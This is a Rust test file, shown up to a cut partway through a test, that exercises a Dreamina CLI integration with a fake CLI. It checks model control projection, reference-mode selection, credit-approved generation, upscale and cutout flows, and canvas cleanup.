use std::path::PathBuf;
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::{Arc, Mutex};
use std::time::Duration;

use async_trait::async_trait;
use serde_json::{Value, json};
use tokio::sync::watch;
use tokio_util::sync::CancellationToken;

use super::dreamina::{
    CliReply, Counts, DREAMINA_LANE, Dreamina, DreaminaCli, DreaminaRequest, EDIT_CUTOUT, EDIT_DEPTH, EDIT_INTERPOLATE, EDIT_PROMOTE, EDIT_UPSCALE,
    JOB_ID_OPTION, MAX_ERROR_CHARS, MEDIA_ALREADY_SUBMITTED, MEDIA_PRICE_DEFERRED, UPDATE_COMMANDS, format_install_error, mode_for, operation_progress,
    option_flags, project, read_result_bounded, read_submissions, register_submitted_hook,
};
use super::jobs::{GeneratedMedia, GenerationRequest, JobEvent, MediaClip, MediaFailure, MediaGenerator, MediaJobs, PriceRequest, ResolvedMedia};
use super::references::{ImageReference, Reference, References, Target};
use super::store::MediaStore;

fn ok(data: Value) -> CliReply {
    CliReply { exit: 0, timed_out: false, body: json!({ "schemaVersion": "2", "ok": true, "data": data }), output: String::new() }
}

/// Rows shaped as `model list` prints them (CLI 1.4.0).
fn image_row() -> Value {
    let flags = json!([
        { "flag": "--prompt", "required": true },
        { "flag": "--ratio", "required": true, "values": ["1:1", "16:9", "9:16"] },
        { "flag": "--resolution", "required": true, "values": ["2K", "4K"] },
        { "flag": "--count", "required": false, "min": 1, "max": 8 }
    ]);
    json!({
        "type": "image", "model": "seedream_4.5", "displayName": "Seedream 4.5",
        "modes": [
            { "name": "i2i", "flags": flags, "references": { "min": 1, "max": 6, "types": [{ "mediaType": "image", "min": 1, "max": 6 }] }, "vipResolutions": ["4K"] },
            { "name": "t2i", "flags": flags, "references": { "min": 0, "max": 0, "types": [] }, "vipResolutions": ["4K"] }
        ]
    })
}

/// A model whose shape and quality are its own to choose unless the user picks one (GPT Image 2.5 on Dreamina).
fn optional_settings_row() -> Value {
    let flags = json!([
        { "flag": "--prompt", "required": true },
        { "flag": "--ratio", "required": false, "values": ["1:1", "16:9"] },
        { "flag": "--resolution", "required": true, "values": ["1K", "2K"] },
        { "flag": "--quality", "required": false, "values": ["low", "medium", "high"] }
    ]);
    json!({
        "type": "image", "model": "gpt_image_flare", "displayName": "GPT Image Flare",
        "modes": [{ "name": "t2i", "flags": flags, "references": { "min": 0, "max": 0, "types": [] } }]
    })
}

fn video_row() -> Value {
    let flags = json!([
        { "flag": "--prompt", "required": true },
        { "flag": "--ratio", "required": true, "values": ["16:9", "9:16"] },
        { "flag": "--resolution", "required": true, "values": ["480p", "720p"] },
        { "flag": "--duration", "required": true, "min": 4, "max": 15, "step": 1 }
    ]);
    json!({
        "type": "video", "model": "seedance_2.5", "displayName": "Dreamina Seedance 2.5",
        "modes": [
            { "name": "first_last_frame", "flags": flags, "references": { "min": 2, "max": 2, "types": [{ "mediaType": "image", "min": 2, "max": 2 }] } },
            { "name": "first_last_frame", "flags": flags, "references": { "min": 1, "max": 1, "types": [{ "mediaType": "image", "min": 1, "max": 1 }] } },
            { "name": "m2v", "flags": flags, "references": { "min": 1, "max": 12, "types": [
                { "mediaType": "image", "min": 0, "max": 9 }, { "mediaType": "video", "min": 0, "max": 3 }, { "mediaType": "audio", "min": 0, "max": 3 }
            ] }, "forbiddenParamCombinations": { "resolution": { "data_type": "string", "string_value": "720p" } } },
            { "name": "t2v", "flags": flags, "references": { "min": 0, "max": 0, "types": [] } }
        ]
    })
}

fn listed_lengths_row() -> Value {
    json!({
        "type": "video", "model": "ltx_2.5_pro", "displayName": "LTX 2.5 Pro",
        "modes": [{ "name": "t2v", "flags": [{ "flag": "--duration", "required": true, "values": ["6", "8", "10"] }], "references": { "min": 0, "max": 0, "types": [] } }]
    })
}

/// A model that renders drafts, as `model list` prints it.
fn draft_row() -> Value {
    json!({
        "type": "video", "model": "seedance_2.5_draft", "displayName": "Seedance 2.5 Draft",
        "modes": [{ "name": "t2v", "flags": [
            { "flag": "--prompt", "required": true }, { "flag": "--duration", "required": true, "min": 4, "max": 30 }
        ], "references": { "min": 0, "max": 0, "types": [] } }]
    })
}

/// A speech model whose voice comes from its references or its words, or is read from its voice list.
fn speech_row() -> Value {
    json!({
        "type": "audio", "model": "seed_audio_v1", "displayName": "Seed Audio",
        "modes": [
            { "name": "tts", "scenario": "omni-dubbing", "flags": [
                { "flag": "--scenario", "required": true, "values": ["omni-dubbing"] }, { "flag": "--prompt", "required": true }
            ], "references": { "min": 0, "max": 3, "types": [{ "mediaType": "image", "min": 0, "max": 1 }, { "mediaType": "audio", "min": 0, "max": 3 }],
                "mutuallyExclusiveTypes": ["image", "audio"] } },
            { "name": "tts", "scenario": "text-reading", "flags": [
                { "flag": "--scenario", "required": true, "values": ["text-reading"] }, { "flag": "--voice-name", "required": true }, { "flag": "--prompt", "required": true }
            ], "references": { "min": 0, "max": 1, "types": [{ "mediaType": "audio", "min": 0, "max": 1 }] } }
        ]
    })
}

/// A plain speech model, as `model list` prints it: its words alone, read in a voice from its list.
fn plain_speech_row() -> Value {
    json!({
        "type": "audio", "model": "legacy_tts", "displayName": "Seed TTS",
        "modes": [{ "name": "tts", "flags": [{ "flag": "--prompt", "required": true }], "references": { "min": 0, "max": 0, "types": [] } }]
    })
}

/// `voice list` pages of `model` as the service prints them: one voice a page, the tags in Chinese.
fn voice_page(model: &str, offset: &str) -> Value {
    let (voice, more) = match offset {
        "0" => {
            (json!({ "voiceName": "Good Guy", "voiceId": "1921", "tags": { "accent": "适合口播", "age": "青年", "gender": "男", "language": "英文" } }), true)
        }
        _ => (json!({ "voiceName": "Queen", "voiceId": "1922", "tags": { "gender": "女" } }), false),
    };
    let mut models = serde_json::Map::new();
    models.insert(model.to_owned(), json!({ "items": [voice], "hasMore": more, "nextOffset": 1 }));
    json!({ "models": models })
}

/// The CLI as the service answers it: every call is recorded, a download writes the result file, a
/// generation returns as many results as its `--count`.
struct FakeCli {
    calls: Mutex<Vec<Vec<String>>>,
    price: i64,
    result: Vec<u8>,
    vip: bool,
    /// The `meta.updateRecommendation` every reply carries.
    update: Option<Value>,
    /// The edition `version` reports.
    distribution: Mutex<Value>,
    installed: Mutex<Vec<(String, String)>>,
    /// The CLI's own sign-in: cleared by `auth logout`, made again by `auth wait`.
    signed_in: AtomicBool,
    /// Every cutout is refused, as for a picture without a subject.
    refuse_cutout: AtomicBool,
    /// Every node save is refused, as for a reference the canvas no longer holds.
    refuse_saves: AtomicBool,
    /// Deletions go through while this is open; a test closes it to see what happens before a node is taken off.
    deletions: watch::Sender<bool>,
    /// The nodes taken off the canvas, in order.
    deleted: watch::Sender<Vec<String>>,
}

impl FakeCli {
    fn new(price: i64) -> Arc<Self> {
        Arc::new(Self::with(price, true, None))
    }

    fn with(price: i64, vip: bool, update: Option<Value>) -> Self {
        Self {
            calls: Mutex::default(),
            price,
            result: b"\x89PNG\r\n\x1a\nresult".to_vec(),
            vip,
            update,
            distribution: Mutex::new(json!("global")),
            installed: Mutex::default(),
            signed_in: AtomicBool::new(true),
            refuse_cutout: AtomicBool::new(false),
            refuse_saves: AtomicBool::new(false),
            deletions: watch::channel(true).0,
            deleted: watch::channel(Vec::new()).0,
        }
    }

    fn calls(&self) -> Vec<Vec<String>> {
        self.calls.lock().unwrap().clone()
    }

    /// The first two words of every call (`node quote`, `resource download`, …).
    fn steps(&self) -> Vec<String> {
        self.calls().iter().map(|call| call.iter().take(2).cloned().collect::<Vec<_>>().join(" ")).collect()
    }

    fn call_of(&self, step: &str) -> Vec<String> {
        self.calls().into_iter().find(|call| call.iter().take(2).cloned().collect::<Vec<_>>().join(" ") == step).unwrap_or_default()
    }

    fn last_of(&self, step: &str) -> Vec<String> {
        self.calls().into_iter().rev().find(|call| call.iter().take(2).cloned().collect::<Vec<_>>().join(" ") == step).unwrap_or_default()
    }
}

fn value_of<'a>(args: &'a [String], name: &str) -> &'a str {
    args.iter().find_map(|arg| arg.strip_prefix(&format!("{name}="))).unwrap_or_default()
}

#[async_trait]
impl DreaminaCli for FakeCli {
    async fn installed(&self) -> bool {
        true
    }

    async fn install(&self, terminal: &str, command: &str) -> Result<(), String> {
        self.installed.lock().unwrap().push((terminal.to_owned(), command.to_owned()));
        Ok(())
    }

    async fn run(&self, args: Vec<String>, _timeout: Duration, _cancel: Option<CancellationToken>) -> CliReply {
        if args.starts_with(&["node".to_owned(), "delete".to_owned()]) {
            let _ = self.deletions.subscribe().wait_for(|open| *open).await;
        }
        let mut reply = self.answer(&args);
        if let Some(update) = &self.update {
            reply.body["meta"] = json!({ "updateRecommendation": update });
        }
        reply
    }
}

impl FakeCli {
    fn answer(&self, args: &[String]) -> CliReply {
        self.calls.lock().unwrap().push(args.to_vec());
        let words: Vec<&str> = args.iter().map(String::as_str).collect();
        match words.as_slice() {
            ["auth", "status", ..] => ok(json!({ "loggedIn": self.signed_in.load(Ordering::SeqCst) })),
            ["auth", "logout", ..] => {
                self.signed_in.store(false, Ordering::SeqCst);
                ok(json!({ "loggedOut": true }))
            }
            ["auth", "login", ..] => ok(json!({ "status": "authorization_required", "challenge": {
                "deviceCode": "device-1", "userCode": "ABCD-1234", "verificationUri": "https://dreamina.example/device", "expiresAt": "2030-01-01T00:00:00Z"
            } })),
            ["auth", "wait", ..] => {
                self.signed_in.store(true, Ordering::SeqCst);
                ok(json!({ "status": "logged_in" }))
            }
            ["version", ..] => ok(json!({ "version": "1.4.0", "distribution": self.distribution.lock().unwrap().clone() })),
            ["auth", "account", ..] => ok(json!({ "displayName": "jaeyoung", "availableCredits": "59026", "isVip": self.vip })),
            ["model", "list", "--type", "image"] => ok(json!({ "items": [image_row()] })),
            ["model", "list", "--type", "video"] => ok(json!({ "items": [video_row(), draft_row()] })),
            ["model", "list", "--type", "audio"] => ok(json!({ "items": [speech_row(), plain_speech_row()] })),
            ["voice", "list", ..] => ok(voice_page(value_of(args, "--model"), value_of(args, "--offset"))),
            ["model", "seedance_2.5_draft"] => ok(json!({ "matches": [{ "kind": "generation", "generation": {
                "model": "seedance_2.5_draft", "generationKind": "sample",
                "draftPromotion": { "params": [{ "name": "resolution", "rule": { "kind": "enum", "stringValues": ["1080p", "4k"] } }] }
            } }] })),
            ["model", _] => ok(json!({ "matches": [] })),
            ["canvas", "create", ..] => ok(json!({ "project": { "projectId": "project-1", "webUrl": "https://dreamina.example/canvas" } })),
            ["node", "create", ..] if self.refuse_saves.load(Ordering::SeqCst) => CliReply {
                exit: 1,
                timed_out: false,
                body: json!({ "ok": false, "error": { "code": 1, "message": "A reference resource was not found." } }),
                output: String::new(),
            },
            // CLI 1.4.0 saves no image node without a title unless it runs at once.
            ["node", "create", "image", ..] if !args.iter().any(|arg| arg == "--run" || arg.starts_with("--title=")) => CliReply {
                exit: 2,
                timed_out: false,
                body: json!({ "ok": false, "error": { "code": 2, "message": "The request parameters are invalid.", "diagnostics": [
                    { "detail": "title is required when creating an image node." }
                ] } }),
                output: String::new(),
            },
            ["node", "create", ..] => ok(json!({ "node": { "nodeId": value_of(args, "--node-id") } })),
            ["resource", "upload", ..] => ok(json!({ "resourceId": "upload-1", "mediaType": value_of(args, "--type") })),
            ["node", "cutout", ..] if self.refuse_cutout.load(Ordering::SeqCst) => ok(json!({
                "items": [{ "sourceNodeId": value_of(args, "--node-id"), "state": "failed", "error": { "message": "No subject was found." } }]
            })),
            ["node", "upscale" | "cutout" | "interpolate" | "depth-capture", "image" | "video", ..] => ok(json!({
                "items": [{
                    "sourceNodeId": value_of(args, "--node-id"), "submitId": value_of(args, "--submit-id"), "nodeId": "node_output",
                    "resourceIds": [], "state": "submitted", "authorizedCredits": self.price
                }],
                "totalMaxCredits": self.price
            })),
            ["node", "promote", "video-sample", ..] => {
                ok(json!({ "nodeId": "node_final", "resourceIds": [], "authorizedCredits": self.price, "totalMaxCredits": self.price }))
            }
            ["node", "quote", ..] => {
                ok(json!({ "items": [{ "nodeId": value_of(args, "--node-id"), "maxCredits": self.price }], "totalMaxCredits": self.price }))
            }
            ["node", "confirm", ..] => ok(json!({ "creditConfirmationToken": "token-1", "creditCeiling": self.price })),
            // Dreamina records each result one credit below the price it named.
            ["node", "show", ..] => {
                let resources: Vec<Value> = (1..=8)
                    .map(|n| json!({ "resourceId": format!("resource-{n}"), "type": "image", "status": "success", "creditsAmount": self.price - 1 }))
                    .collect();
                ok(json!({ "nodes": [{ "node": { "nodeId": value_of(args, "--node-id"), "resources": resources } }] }))
            }
            ["node", "run", ..] => {
                ok(json!({ "items": [{ "nodeId": value_of(args, "--node-id"), "submitId": value_of(args, "--submit-id"), "state": "submitted" }] }))
            }
            ["operation", "wait", ..] => {
                let created = self.calls().into_iter().rev().find(|call| call.starts_with(&["node".to_owned(), "create".to_owned()])).unwrap_or_default();
                let count = value_of(&created, "--count").parse::<usize>().unwrap_or(1);
                let resources: Vec<Value> = (1..=count).map(|n| json!({ "resourceId": format!("resource-{n}"), "state": "succeeded" })).collect();
                ok(json!({ "state": "succeeded", "resources": resources }))
            }
            ["resource", "download", resource, ..] => {
                let folder = PathBuf::from(value_of(args, "--output"));
                std::fs::create_dir_all(&folder).unwrap();
                let path = folder.join("result.png");
                let bytes = [self.result.as_slice(), resource.as_bytes()].concat();
                std::fs::write(&path, &bytes).unwrap();
                ok(json!({ "resourceId": resource, "path": path.to_string_lossy(), "size": bytes.len(), "contentType": "image/png" }))
            }
            ["node", "delete", "confirm", ..] => ok(json!({ "deleteConfirmationToken": "delete-1" })),
            ["node", "delete", ..] => {
                self.deleted.send_modify(|nodes| nodes.push(value_of(args, "--node-id").to_owned()));
                ok(json!({ "nodeIds": [value_of(args, "--node-id")] }))
            }
            _ => CliReply {
                exit: 1,
                timed_out: false,
                body: json!({ "ok": false, "error": { "code": 1, "message": "unexpected call" } }),
                output: String::new(),
            },
        }
    }
}

async fn connected(price: i64) -> (tempfile::TempDir, Arc<FakeCli>, Arc<Dreamina>) {
    let dir = tempfile::tempdir().unwrap();
    let cli = FakeCli::new(price);
    let dreamina = Dreamina::new(cli.clone(), dir.path(), mixdog_rt::testing::tokens().durability_io);
    let status = dreamina.set(&json!({ "connected": true })).await.unwrap();
    assert_eq!(status["connected"], true);
    (dir, cli, dreamina)
}

async fn generate_image(dreamina: &Arc<Dreamina>, options: Value) -> Result<super::jobs::GeneratedMedia, super::jobs::MediaFailure> {
    let cancel = CancellationToken::new();
    dreamina
        .generate(DreaminaRequest {
            kind: "image",
            model: "seedream_4.5",
            prompt: "an orange cat by a rainy window",
            options: &options,
            references: Vec::new(),
            clips: &[],
            cancel: &cancel,
            progress: &|_| {},
        })
        .await
}

/// One generation of `kind` on `model` with these sources.
async fn generate(
    dreamina: &Arc<Dreamina>,
    (kind, model): (&str, &str),
    options: Value,
    references: Vec<ImageReference>,
    clips: &[MediaClip],
) -> Result<super::jobs::GeneratedMedia, super::jobs::MediaFailure> {
    let cancel = CancellationToken::new();
    dreamina.generate(DreaminaRequest { kind, model, prompt: "Hello there", options: &options, references, clips, cancel: &cancel, progress: &|_| {} }).await
}

fn clip(kind: &'static str, mime: &str, asset: Option<Value>) -> MediaClip {
    MediaClip { kind, mime: mime.into(), name: "clip".into(), bytes: b"clip bytes".as_slice().into(), asset }
}

fn deleted_nodes(cli: &FakeCli) -> Vec<String> {
    cli.calls()
        .iter()
        .filter(|call| call.starts_with(&["node".to_owned(), "delete".to_owned()]) && !call.contains(&"confirm".to_owned()))
        .map(|call| value_of(call, "--node-id").to_owned())
        .collect()
}

/// A finished image as an edit receives it.
async fn finished_image() -> ImageReference {
    const PNG: &str = "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNkYPhfDwAChwGA60e6kgAAAABJRU5ErkJggg==";
    mixdog_core_api::mock::install_mock_image_supply();
    let target = Target { endpoint: "cli://dreamina-canvas/resource/upload", account: DREAMINA_LANE, model: EDIT_UPSCALE, operation: "image-generation" };
    References::new(vec![Reference::base64(PNG)], 1).prepare(&target).await.unwrap().remove(0)
}

async fn edit_image(dreamina: &Arc<Dreamina>, model: &str, options: Value, prompt: &str) -> Result<super::jobs::GeneratedMedia, super::jobs::MediaFailure> {
    let cancel = CancellationToken::new();
    let references = vec![finished_image().await];
    dreamina.generate(DreaminaRequest { kind: "image", model, prompt, options: &options, references, clips: &[], cancel: &cancel, progress: &|_| {} }).await
}

/// The Studio offers only what the model takes: its prompt-only mode's shapes and sizes, a continuous
/// length range or the listed lengths, the most reference images any mode takes, and how many files omni
/// reference takes in all.
#[test]
fn each_model_publishes_the_controls_its_modes_accept() {
    let projected = project(&[image_row(), video_row(), listed_lengths_row()]);
    let image = &projected.image[0];
    assert_eq!((image.id.as_str(), image.label.as_str()), ("seedream_4.5", "Seedream 4.5"));
    assert_eq!(
        image.controls,
        json!({ "aspectRatio": ["1:1", "16:9", "9:16"], "resolution": ["2K", "4K"], "maxCount": 8, "background": ["auto", "transparent"], "maxReferences": 6 })
    );
    assert_eq!(projected.video[0].controls["durationRange"], json!([4, 15]));
    assert_eq!(projected.video[0].controls["maxReferences"], 9);
    assert_eq!(projected.video[0].controls["referenceModes"], json!(["first_last_frame", "m2v"]));
    assert_eq!(projected.video[0].controls["maxFrames"], 2, "a first and a last frame");
    assert_eq!(projected.video[0].controls["maxTotalReferences"], 12, "nine pictures, three videos and three sounds within twelve");
    assert_eq!(projected.video[1].controls["durations"], json!([6, 8, 10]));
    assert!(projected.video[1].controls.get("referenceModes").is_none(), "a model without reference modes offers no choice");
}

/// A model with a single way of taking pictures still names it, so Studio can tell what each picture is.
#[test]
fn a_model_with_one_reference_mode_names_it_with_the_frames_it_pins() {
    let flags = json!([{ "flag": "--prompt", "required": true }]);
    let row = json!({
        "type": "video", "model": "veo_3.1_lite", "displayName": "Veo 3.1 Lite",
        "modes": [
            { "name": "first_last_frame", "flags": flags, "references": { "min": 1, "max": 1, "types": [{ "mediaType": "image", "min": 1, "max": 1 }] } },
            { "name": "t2v", "flags": flags, "references": { "min": 0, "max": 0, "types": [] } }
        ]
    });
    let controls = &project(&[row]).video[0].controls;
    assert_eq!((controls["referenceModes"].clone(), controls["maxFrames"].clone()), (json!(["first_last_frame"]), json!(1)));
}

/// The CLI names no maker: a model is listed under its line, its name before the version without the
/// service's own name, and a line extending a shorter one of its kind is that one.
#[test]
fn each_model_is_listed_under_the_line_its_name_starts_with() {
    let row = |kind: &str, id: &str, name: &str| json!({ "type": kind, "model": id, "displayName": name, "modes": [] });
    let projected = project(&[
        row("image", "gemini_3_image_pro", "Nano Banana Pro"),
        row("image", "jm_image_model_gg_bp_21", "Nano Banana 2.1"),
        row("image", "gpt_image_2", "GPT Image 2"),
        row("video", "seedance_2.5_flash", "Dreamina Seedance 2.5 Flash"),
        row("video", "grok_imagine_1.5", "Grok Imagine Video 1.5"),
        row("video", "grok_imagine_1.5_lite", "Grok Imagine 1.5 Lite"),
        row("audio", "elevenlabs_v3", "ElevenLabs v3"),
        row("audio", "legacy_tts", "Seed TTS"),
    ]);
    let brands = |models: &[super::catalog::Model]| models.iter().map(|model| model.brand.clone().unwrap_or_default()).collect::<Vec<_>>();
    assert_eq!(brands(&projected.image), ["Nano Banana", "Nano Banana", "GPT Image"]);
    assert_eq!(brands(&projected.video), ["Seedance", "Grok Imagine", "Grok Imagine"]);
    assert_eq!(brands(&projected.audio), ["ElevenLabs", "Seed TTS"]);
}

/// Dreamina gives no release dates: a line stays where the CLI first lists it, its higher versions first and
/// a name without one after them.
#[test]
fn each_line_lists_its_newest_version_first_where_the_cli_first_lists_it() {
    let row = |kind: &str, id: &str, name: &str| json!({ "type": kind, "model": id, "displayName": name, "modes": [] });
    let projected = project(&[
        row("image", "gemini_3_image_pro", "Nano Banana Pro"),
        row("image", "gpt_image_2", "GPT Image 2"),
        row("image", "seedream_4.5", "Seedream 4.5"),
        row("image", "jm_image_model_gg_bp_21", "Nano Banana 2.1"),
        row("image", "seedream_5.0_pro", "Seedream 5.0 Pro"),
        row("image", "dreamina_gpt_image_2_6_flare", "GPT Image 2.6 Flare"),
        row("image", "seedream_5.5", "Seedream 5.5"),
        row("audio", "elevenlabs_v3", "ElevenLabs v3"),
        row("audio", "elevenlabs_v4", "ElevenLabs v4"),
    ]);
    let labels = |models: &[super::catalog::Model]| models.iter().map(|model| model.label.clone()).collect::<Vec<_>>();
    let image = ["Nano Banana 2.1", "Nano Banana Pro", "GPT Image 2.6 Flare", "GPT Image 2", "Seedream 5.5", "Seedream 5.0 Pro", "Seedream 4.5"];
    assert_eq!(labels(&projected.image), image);
    assert_eq!(labels(&projected.audio), ["ElevenLabs v4", "ElevenLabs v3"]);
}

/// A setting the model does not require starts as Dreamina's own choice, as on its site: "auto" leads its
/// values and sends no flag, while a value picked is sent and a required setting is never left out.
#[test]
fn a_setting_the_model_does_not_require_is_left_to_dreamina_until_one_is_picked() {
    let row = optional_settings_row();
    let controls = &project(std::slice::from_ref(&row)).image[0].controls;
    assert_eq!(controls["quality"], json!(["auto", "low", "medium", "high"]));
    assert_eq!(controls["aspectRatio"], json!(["auto", "1:1", "16:9"]));
    assert_eq!(controls["resolution"], json!(["1K", "2K"]));
    let mode = mode_for(&row, Counts::default(), None, false).unwrap();
    let flags = |options: Value| option_flags(mode, "image", &options);
    assert_eq!(flags(json!({ "aspectRatio": "auto", "resolution": "1K", "quality": "auto" })).unwrap(), ["--resolution=1K"]);
    assert_eq!(
        flags(json!({ "aspectRatio": "16:9", "resolution": "1K", "quality": "medium" })).unwrap(),
        ["--ratio=16:9", "--resolution=1K", "--quality=medium"]
    );
    assert!(flags(json!({ "resolution": "auto" })).is_err());
}

/// One reference image is a video's first frame, two its first and last frames, more a multi-reference
/// video; a reference mode the user chose wins when it takes the references.
#[test]
fn the_reference_count_chooses_the_mode() {
    let (video, image) = (video_row(), image_row());
    let mode = |row: &Value, images, chosen| {
        mode_for(row, Counts { image: images, ..Counts::default() }, chosen, false)
            .map(|mode| (mode["name"].as_str().unwrap().to_owned(), mode["references"]["max"].as_i64().unwrap()))
    };
    assert_eq!(mode(&video, 0, None), Some(("t2v".to_owned(), 0)));
    assert_eq!(mode(&video, 1, None), Some(("first_last_frame".to_owned(), 1)));
    assert_eq!(mode(&video, 2, None), Some(("first_last_frame".to_owned(), 2)));
    assert_eq!(mode(&video, 3, None), Some(("m2v".to_owned(), 12)));
    assert_eq!(mode(&video, 10, None), None);
    assert_eq!(mode(&video, 1, Some("m2v")), Some(("m2v".to_owned(), 12)), "one image can be an omni reference");
    assert_eq!(mode(&video, 0, Some("m2v")), Some(("t2v".to_owned(), 0)), "no references: the prompt-only mode");
    assert_eq!(mode(&video, 3, Some("first_last_frame")), Some(("m2v".to_owned(), 12)), "a mode that cannot take them is passed over");
    assert_eq!(mode(&image, 0, None).unwrap().0, "t2i");
    assert_eq!(mode(&image, 2, None).unwrap().0, "i2i");
    let clips = |video, audio| mode_for(&video_row(), Counts { image: 1, video, audio }, None, false).map(|mode| mode["name"].clone());
    assert_eq!(clips(1, 0), Some(json!("m2v")), "a video clip makes it a multi-reference video");
    assert_eq!(clips(0, 4), None, "no mode takes four audio clips");
}

/// Speech in a chosen voice reads the text in it; without one the voice comes from the references, a
/// picture or audio clips but never both.
#[test]
fn speech_reads_in_the_chosen_voice_or_takes_it_from_one_kind_of_reference() {
    let row = speech_row();
    let scenario = |counts: Counts, voiced| mode_for(&row, counts, None, voiced).map(|mode| mode["scenario"].clone());
    assert_eq!(scenario(Counts::default(), true), Some(json!("text-reading")));
    assert_eq!(scenario(Counts::default(), false), Some(json!("omni-dubbing")));
    assert_eq!(scenario(Counts { audio: 3, ..Counts::default() }, false), Some(json!("omni-dubbing")));
    assert_eq!(scenario(Counts { image: 1, audio: 1, ..Counts::default() }, false), None, "a picture and voice clips are kept apart");
    assert_eq!(scenario(Counts { image: 1, ..Counts::default() }, true), None, "a voice from the list reads alone");
}

/// A combination the mode forbids is refused with the values it names.
#[test]
fn a_forbidden_combination_is_refused() {
    let video = video_row();
    let three = Counts { image: 3, ..Counts::default() };
    let m2v = mode_for(&video, three, None, false).unwrap();
    let refusal = option_flags(m2v, "video", &json!({ "resolution": "720p", "duration": 5 })).unwrap_err();
    assert_eq!(refusal, "This model does not take resolution 720p with these references.");
    assert!(option_flags(m2v, "video", &json!({ "resolution": "480p", "duration": 5 })).is_ok());
    let first = mode_for(&video, Counts { image: 1, ..Counts::default() }, None, false).unwrap();
    assert!(option_flags(first, "video", &json!({ "resolution": "720p" })).is_ok(), "only the mode that forbids it refuses it");
    let count = option_flags(mode_for(&image_row(), Counts::default(), None, false).unwrap(), "image", &json!({ "count": 9 })).unwrap_err();
    assert_eq!(count, "9 is not offered for count by this model.");
}

/// A generation is saved, priced, approved at its price, run under its own submit id, followed, downloaded
/// and taken off the canvas; the canvas is created once and kept for the next generation.
#[tokio::test]
async fn a_generation_is_approved_at_its_price_and_leaves_nothing_on_the_canvas() {
    let (_dir, cli, dreamina) = connected(6).await;
    let media = generate_image(&dreamina, json!({ "aspectRatio": "16:9", "resolution": "2K" })).await.unwrap();
    assert_eq!(media.outputs.len(), 1);
    assert_eq!(media.outputs[0].bytes, [cli.result.as_slice(), b"resource-1"].concat());
    assert_eq!((media.outputs[0].mime.as_str(), media.credits), ("image/png", Some(6)));
    let create = cli.call_of("node create");
    assert!(
        create.contains(&"--mode=t2i".to_owned()) && create.contains(&"--ratio=16:9".to_owned()) && create.contains(&"--resolution=2K".to_owned()),
        "{create:?}"
    );
    let node = value_of(&create, "--node-id").to_owned();
    assert!(cli.call_of("node confirm").contains(&"--credit-ceiling=6".to_owned()));
    let run = cli.call_of("node run");
    assert_eq!(value_of(&run, "--credit-token"), "token-1");
    let submit = value_of(&run, "--submit-id").to_owned();
    assert_eq!(cli.call_of("operation wait")[2], submit);
    assert_eq!(value_of(&cli.calls().last().unwrap().clone(), "--node-id"), node, "the node is deleted last");

    generate_image(&dreamina, json!({ "aspectRatio": "1:1", "resolution": "4K" })).await.unwrap();
    assert_eq!(cli.steps().iter().filter(|step| *step == "canvas create").count(), 1);
}

/// A count is one generation: one node asked for that many results, one approval, every result downloaded.
#[tokio::test]
async fn a_count_is_one_generation_with_every_result() {
    let (_dir, cli, dreamina) = connected(12).await;
    let media = generate_image(&dreamina, json!({ "aspectRatio": "1:1", "resolution": "2K", "count": 2 })).await.unwrap();
    assert!(cli.call_of("node create").contains(&"--count=2".to_owned()));
    assert_eq!(cli.steps().iter().filter(|step| *step == "node run").count(), 1);
    let tails: Vec<Vec<u8>> = media.outputs.iter().map(|output| output.bytes[cli.result.len()..].to_vec()).collect();
    assert_eq!(tails, [b"resource-1".to_vec(), b"resource-2".to_vec()]);
    assert_eq!(media.credits, Some(12), "the whole bundle's price");
}

/// An upscale saves the finished image as a node of its own, runs a smart upscale on that node with the
/// credit limit as the approved ceiling, downloads what it made and takes both nodes off the canvas.
#[tokio::test]
async fn an_upscale_reworks_the_image_under_the_credit_limit_and_leaves_nothing_on_the_canvas() {
    let (_dir, cli, dreamina) = connected(8).await;
    let media = edit_image(&dreamina, EDIT_UPSCALE, json!({ "resolution": "4K" }), "an orange cat").await.unwrap();
    assert_eq!(media.outputs.len(), 1);
    assert_eq!(media.credits, Some(8));
    let import = cli.call_of("node create");
    assert_eq!(value_of(&import, "--resource-id"), "upload-1");
    assert_eq!(value_of(&import, "--title"), "an orange cat", "the source is named by the work's prompt");
    assert!(import.contains(&"--import-kind=local_upload".to_owned()), "{import:?}");
    let source = value_of(&import, "--node-id").to_owned();
    let upscale = cli.call_of("node upscale");
    assert_eq!(value_of(&upscale, "--node-id"), source);
    for flag in ["--mode=pro", "--resolution=4K", "--credit-ceiling=100"] {
        assert!(upscale.contains(&flag.to_owned()), "{flag} in {upscale:?}");
    }
    assert_eq!(cli.call_of("operation wait")[2], value_of(&upscale, "--submit-id"));
    let deleted: Vec<String> = cli
        .calls()
        .iter()
        .filter(|call| call.starts_with(&["node".to_owned(), "delete".to_owned()]) && !call.contains(&"confirm".to_owned()))
        .map(|call| value_of(call, "--node-id").to_owned())
        .collect();
    assert_eq!(deleted, [source, "node_output".to_owned()]);
    assert!(!cli.steps().iter().any(|step| step == "node quote" || step == "node confirm"), "an edit is bounded by its ceiling alone");

    edit_image(&dreamina, EDIT_CUTOUT, json!({}), " ").await.unwrap();
    assert_eq!(value_of(&cli.last_of("node create"), "--title"), "Mixdog Studio", "a work without a prompt takes the canvas's name");
    let cutout = cli.call_of("node cutout");
    assert!(cutout.contains(&"--credit-ceiling=100".to_owned()) && !cutout.iter().any(|arg| arg.starts_with("--resolution")), "{cutout:?}");
}

/// A transparent picture is made, then cut out from its background under the credit limit, and carries
/// what Dreamina recorded for it and for its cutout. A cutout Dreamina refuses leaves the paid picture as
/// made instead of failing the run.
#[tokio::test]
async fn a_transparent_picture_is_cut_out_once_made_or_kept_as_made() {
    let (_dir, cli, dreamina) = connected(6).await;
    let media = generate_image(&dreamina, json!({ "aspectRatio": "1:1", "background": "transparent" })).await.unwrap();
    assert_eq!(media.outputs.len(), 1);
    assert_eq!(media.credits, Some(12), "the generation's price and the cutout's ceiling");
    assert_eq!(media.outputs[0].meta["credits"], 10, "the picture's record and its cutout's");
    let generated = value_of(&cli.call_of("node create"), "--node-id").to_owned();
    let imported = value_of(&cli.last_of("node create"), "--node-id").to_owned();
    let cutout = cli.call_of("node cutout");
    assert_eq!(value_of(&cutout, "--node-id"), imported);
    assert_eq!(value_of(&cutout, "--credit-ceiling"), "94", "cutout gets only what remains of the 100-credit limit after the 6-credit generation");
    assert_eq!(deleted_nodes(&cli), [imported, "node_output".to_owned(), generated], "the generation goes once its picture is cut out");

    cli.refuse_cutout.store(true, Ordering::SeqCst);
    let kept = generate_image(&dreamina, json!({ "background": "transparent" })).await.unwrap();
